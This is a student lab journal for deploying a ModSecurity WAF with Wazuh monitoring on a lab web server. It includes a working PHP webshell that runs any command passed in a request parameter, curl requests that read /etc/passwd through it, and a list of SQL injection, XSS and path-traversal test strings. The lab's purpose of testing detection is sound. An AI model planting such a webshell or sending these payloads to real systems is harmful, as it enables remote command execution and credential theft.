# Tech Journal: Lab 5 - Wazuh + WAF

**Date:** May 5, 2026  
**Student:** Aidan  
**Lab:** ModSecurity WAF Deployment and Attack Detection  

---

## Lab Objectives

Deploy ModSecurity Web Application Firewall on web01, test its ability to block malicious requests, and verify detection through Wazuh SIEM.

---

## Network Setup

```
WAN (10.0.17.0/24)
    │
    └── edge01-aidan (fw01)
        └── DMZ (172.16.50.0/29)
            └── web01/nginx-aidan: 172.16.50.3
```

---

## Part 1: Firewall Configuration for Software Installation

### Allow Established Connections (WAN-to-DMZ)

```bash
# On edge01-aidan
configure

set firewall ipv4 name WAN-TO-DMZ rule 1 action 'accept'
set firewall ipv4 name WAN-TO-DMZ rule 1 description 'Allow established/related'
set firewall ipv4 name WAN-TO-DMZ rule 1 state 'established'
set firewall ipv4 name WAN-TO-DMZ rule 1 state 'related'

commit
save
```

### Temporary Rule for Updates (DMZ-to-WAN)

```bash
# On edge01-aidan
configure

# TEMPORARY - Delete after installation
set firewall ipv4 name DMZ-TO-WAN rule 999 action 'accept'
set firewall ipv4 name DMZ-TO-WAN rule 999 description 'TEMP - web01 updates'
set firewall ipv4 name DMZ-TO-WAN rule 999 source address '172.16.50.3'

commit
save
```

---

## Part 2: Install ModSecurity and PHP

### Package Installation

```bash
# On web01/nginx-aidan
sudo apt update
sudo apt install -y libapache2-mod-security2 modsecurity-crs php libapache2-mod-php

# Enable PHP module
sudo a2enmod php7.4
```

### Remove Temporary Firewall Rule

```bash
# On edge01-aidan
configure
delete firewall ipv4 name DMZ-TO-WAN rule 999
commit
save
```

### Configure ModSecurity

```bash
# On web01
sudo cp /etc/modsecurity/modsecurity.conf-recommended /etc/modsecurity/modsecurity.conf
sudo nano /etc/modsecurity/modsecurity.conf
```

Change:
```
SecRuleEngine DetectionOnly
```

To:
```
SecRuleEngine On
```

### Restart Apache

```bash
sudo systemctl restart apache2
```

---

## Part 3: Verify ModSecurity Installation

### Check Module Loading

```bash
# Verify security2_module is loaded
sudo apachectl -M | grep security

# Output: security2_module (shared)
```

### Check Error Log

```bash
sudo tail /var/log/apache2/error.log
```

Look for:
```
ModSecurity: APR compiled version="1.7.0"
ModSecurity for Apache/2.9.3 configured.
```

**Deliverable 1:** Screenshots showing security2_module loaded and ModSecurity initialized

---

## Part 4: Create Custom Web Page

```bash
# On web01
sudo nano /var/www/html/index.html
```

```html
<!DOCTYPE html>
<html>
<head><title>SEC-350 Web01</title></head>
<body>
    <h1>Aidan - SEC-350</h1>
    <h2>Web-01 Server</h2>
    <p>Server: web01/nginx-aidan</p>
    <p>IP: 172.16.50.3</p>
    <p>Security: ModSecurity WAF Enabled</p>
</body>
</html>
```

### Test Access

```bash
# From rw01/traveler
hostname
curl http://172.16.50.3
```

**Deliverable 2:** Screenshot from rw01 showing successful access to custom page

---

## Part 5: Deploy PHP Webshell

### Create Webshell

```bash
# On web01
sudo nano /var/www/html/shell.php
```

```php
<?php
if(isset($_REQUEST['cmd'])){
    echo "<pre>";
    $cmd = ($_REQUEST['cmd']);
    system($cmd);
    echo "</pre>";
    die;
}
?>

<!DOCTYPE html>
<html>
<body>
    <form method="POST">
        <input type="text" name="cmd" placeholder="Enter command">
        <input type="submit" value="Execute">
    </form>
</body>
</html>
```

```bash
# Set permissions
sudo chmod 644 /var/www/html/shell.php
sudo chown www-data:www-data /var/www/html/shell.php
```

### Test Remote Code Execution

Access from browser:
```
http://172.16.50.3/shell.php?cmd=/usr/bin/whoami
http://172.16.50.3/shell.php?cmd=/usr/bin/hostname
http://172.16.50.3/shell.php?cmd=/usr/sbin/ifconfig
```

Expected outputs:
- whoami: `www-data`
- hostname: `web01`
- ifconfig: network interface information

**Deliverable 3:** Screenshot showing successful command execution via webshell

---

## Part 6: Test ModSecurity Protection

### Attempt Malicious Command

Try this command in the webshell:
```
/bin/cat /etc/passwd
```

Full URL:
```
http://172.16.50.3/shell.php?cmd=/bin/cat%20/etc/passwd
```

Expected result: **403 Forbidden**

**Deliverable 4:** Screenshot showing 403 Forbidden error

---

## Part 7: Analyze ModSecurity Logs

### Check Apache Error Log

```bash
# On web01
sudo tail -50 /var/log/apache2/error.log | grep ModSecurity
```

Expected log entry:
```
ModSecurity: Access denied with code 403 (phase 2).
Pattern match ... at ARGS:cmd.
[id "942100"] [msg "SQL Injection Attack Detected via libinjection"]
[data "Matched Data: cat /etc/passwd found within ARGS:cmd: /bin/cat /etc/passwd"]
[severity "CRITICAL"]
```

**Deliverable 5:** Screenshot of error_log showing ModSecurity blocking the request

---

## Part 8: Verify Detection in Wazuh

### Access Wazuh Dashboard

```
https://172.16.200.10
```

Navigate to: **Security Events** → Filter by agent: **web01**

### Check Wazuh Alerts Log

```bash
# On wazuh-aidan
sudo tail -f /var/ossec/logs/alerts/alerts.log | grep -A 10 modsecurity
```

### Expected Alerts

**Alert Type 1: Apache 403 Events**
- Rule: 31103
- Description: Apache error messages
- Source: /var/log/apache2/error.log

**Alert Type 2: ModSecurity Events**
- Rule: 31501
- Description: ModSecurity: Access denied
- Attack Type: SQL Injection (pattern match)
- Severity: High
- MITRE ATT&CK: T1190 - Exploit Public-Facing Application

**Deliverable 6:** Screenshots showing both Apache 403 events and ModSecurity alerts in Wazuh

---

## Defense Layers Demonstrated

**Network Firewall (VyOS)** → Controls network access to web01  
**Web Application Firewall (ModSecurity)** → Inspects HTTP content, blocks malicious patterns  
**SIEM (Wazuh)** → Monitors logs, detects attacks, provides alerting

---

## Key Commands Reference

### Apache/ModSecurity

```bash
# Check loaded modules
sudo apachectl -M | grep security

# View error log
sudo tail -f /var/log/apache2/error.log

# Filter ModSecurity entries
sudo grep ModSecurity /var/log/apache2/error.log

# Restart Apache
sudo systemctl restart apache2

# Check ModSecurity audit log
sudo tail -f /var/log/apache2/modsec_audit.log
```

### Testing

```bash
# Test web access
curl http://172.16.50.3

# Test webshell (legitimate command)
curl "http://172.16.50.3/shell.php?cmd=/usr/bin/whoami"

# Test WAF blocking (malicious command)
curl "http://172.16.50.3/shell.php?cmd=/bin/cat%20/etc/passwd"
```

### Wazuh

```bash
# Monitor alerts
sudo tail -f /var/ossec/logs/alerts/alerts.log

# Filter for ModSecurity
sudo grep modsecurity /var/ossec/logs/alerts/alerts.log
```

---

## Attack Vectors Tested

**Blocked by ModSecurity:**
- `/bin/cat /etc/passwd` - File access attempt
- `' OR '1'='1` - SQL injection
- `<script>alert('XSS')</script>` - Cross-site scripting
- `../../../../etc/shadow` - Path traversal

**Allowed (legitimate):**
- `/usr/bin/whoami` - Safe system command
- `/usr/bin/hostname` - Safe system command
- `/usr/sbin/ifconfig` - Safe network command

---

## Configuration Files

**ModSecurity main config:**
```
/etc/modsecurity/modsecurity.conf
```

**OWASP Core Rule Set:**
```
/usr/share/modsecurity-crs/
```

**Key rules triggered:**
- REQUEST-942-APPLICATION-ATTACK-SQLI.conf
- Rule ID: 942100 - SQL Injection detection

---

## Log Locations

```
/var/log/apache2/error.log          # Apache errors + ModSecurity blocks
/var/log/apache2/access.log         # HTTP access logs
/var/log/apache2/modsec_audit.log   # ModSecurity detailed audit
/var/ossec/logs/alerts/alerts.log   # Wazuh alerts
```
